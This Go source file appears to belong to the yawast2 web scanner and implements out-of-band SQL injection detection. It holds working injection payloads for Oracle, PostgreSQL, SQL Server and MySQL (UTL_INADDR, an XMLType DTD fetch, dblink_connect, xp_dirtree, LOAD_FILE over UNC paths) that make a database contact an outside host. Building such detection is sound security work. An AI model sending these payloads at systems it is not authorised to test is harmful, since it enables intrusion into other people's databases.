package sqli

import (
	"context"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

// oobTemplate makes the database look up an out-of-band host ({h}) from
// inside the statement: a function that resolves or connects to a name,
// in an expression that leaves the statement whole (joined to the value
// with || or +, or one more AND), so it runs in any statement the value is
// in, whatever is shown and however long it takes. truncates marks the
// ones that end the statement (SQL Server's xp_dirtree, a procedure, is
// only callable as a statement of its own).
type oobTemplate struct{ dbms, context, tmpl, needs string }

var oobTemplates = []oobTemplate{
	// Oracle: a name lookup, with the resolve privilege (an ACL since 11g);
	// an external DTD through XMLType, on releases before the 2014 fix.
	{"Oracle", "string", "'||(SELECT UTL_INADDR.GET_HOST_ADDRESS('{h}') FROM DUAL)||'", "the resolve network privilege"},
	{"Oracle", "numeric", " +(SELECT LENGTH(UTL_INADDR.GET_HOST_ADDRESS('{h}')) FROM DUAL)*0", "the resolve network privilege"},
	{"Oracle", "order by", ",(SELECT UTL_INADDR.GET_HOST_ADDRESS('{h}') FROM DUAL)", "the resolve network privilege"},
	{"Oracle", "string", `'||(SELECT EXTRACTVALUE(XMLTYPE('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % x SYSTEM "http://{h}/">%x;]><r/>'),'/r') FROM DUAL)||'`, "a release without the 2014 XMLType fix"},
	// PostgreSQL: dblink, where the extension is installed.
	{"PostgreSQL", "string", "'||(SELECT '' FROM dblink_connect('host={h} user=yw dbname=yw connect_timeout=3'))||'", "the dblink extension"},
	{"PostgreSQL", "numeric", " +(SELECT 0 FROM dblink_connect('host={h} user=yw dbname=yw connect_timeout=3'))", "the dblink extension"},
	{"PostgreSQL", "order by", ",(SELECT 1 FROM dblink_connect('host={h} user=yw dbname=yw connect_timeout=3'))", "the dblink extension"},
	// SQL Server: a UNC path read by an extended-events function (VIEW
	// SERVER STATE); xp_dirtree, a procedure, as a statement of its own.
	{"Microsoft SQL Server", "string", `'+(SELECT TOP 1 '' FROM sys.fn_xe_file_target_read_file('\\{h}\yw\yw.xel',NULL,NULL,NULL))+'`, "the server state permission"},
	{"Microsoft SQL Server", "numeric", ` +(SELECT COUNT(*) FROM sys.fn_xe_file_target_read_file('\\{h}\yw\yw.xel',NULL,NULL,NULL))*0`, "the server state permission"},
	{"Microsoft SQL Server", "string", `';EXEC master..xp_dirtree '\\{h}\yw'-- -`, "xp_dirtree"},
	{"Microsoft SQL Server", "numeric", `;EXEC master..xp_dirtree '\\{h}\yw'-- -`, "xp_dirtree"},
	// MySQL and MariaDB: a UNC path read by LOAD_FILE (Windows servers, the
	// FILE privilege, secure_file_priv unset).
	{"MySQL", "string", `' AND (SELECT LOAD_FILE('\\\\{h}\\yw')) IS NULL AND '1'='1`, "a Windows server and the FILE privilege"},
	{"MySQL", "numeric", ` AND (SELECT LOAD_FILE('\\\\{h}\\yw')) IS NULL`, "a Windows server and the FILE privilege"},
}

// outOfBand sends each template that fits the point, each with a host of
// its own: a lookup of one, whenever it comes, is the database running the
// statement the value is in (blind or not, synchronous or not). Only the
// identified database's templates are sent, when one is; all of them
// otherwise. Without an out-of-band session, nothing is sent.
func (t *tester) outOfBand(ctx context.Context) {
	if t.env.Settings.OOB == nil {
		return
	}
	profile := stack.Of(t.env)
	var known []string
	for dbms, key := range profileDBMS {
		if profile.Has(stack.Database, key, stack.Firm) {
			known = append(known, dbms)
		}
	}
	if profile.Has(stack.Database, "mariadb", stack.Firm) {
		known = append(known, "MySQL")
	}
	for _, ot := range oobTemplates {
		if ctx.Err() != nil {
			return
		}
		if (len(known) > 0 && !slices.Contains(known, ot.dbms)) || !fits(ot.context, t.p.Value) ||
			(truncates(ot.tmpl) && !t.p.Idempotent()) {
			continue
		}
		sent := &inject.OOBProbe{}
		var payload string
		ot := ot
		host, ok := t.env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			ev := inject.OOBEvidence(sent, payload, is, map[string]string{"dbms": ot.dbms, "context": ot.context,
				"needs": ot.needs})
			return finding.Finding{
				RuleID: rule, Confidence: inject.OOBConfidence(is),
				Location: finding.Location{URL: t.p.URL.String(), Method: t.p.Method, Parameter: t.p.Name,
					ParameterIn: string(t.p.Location)},
				Evidence: ev,
			}, true
		})
		if !ok {
			return
		}
		payload = strings.ReplaceAll(ot.tmpl, "{h}", host)
		if ex, err := t.send(ctx, payload); err == nil {
			sent.Sent(ex)
		}
	}
}
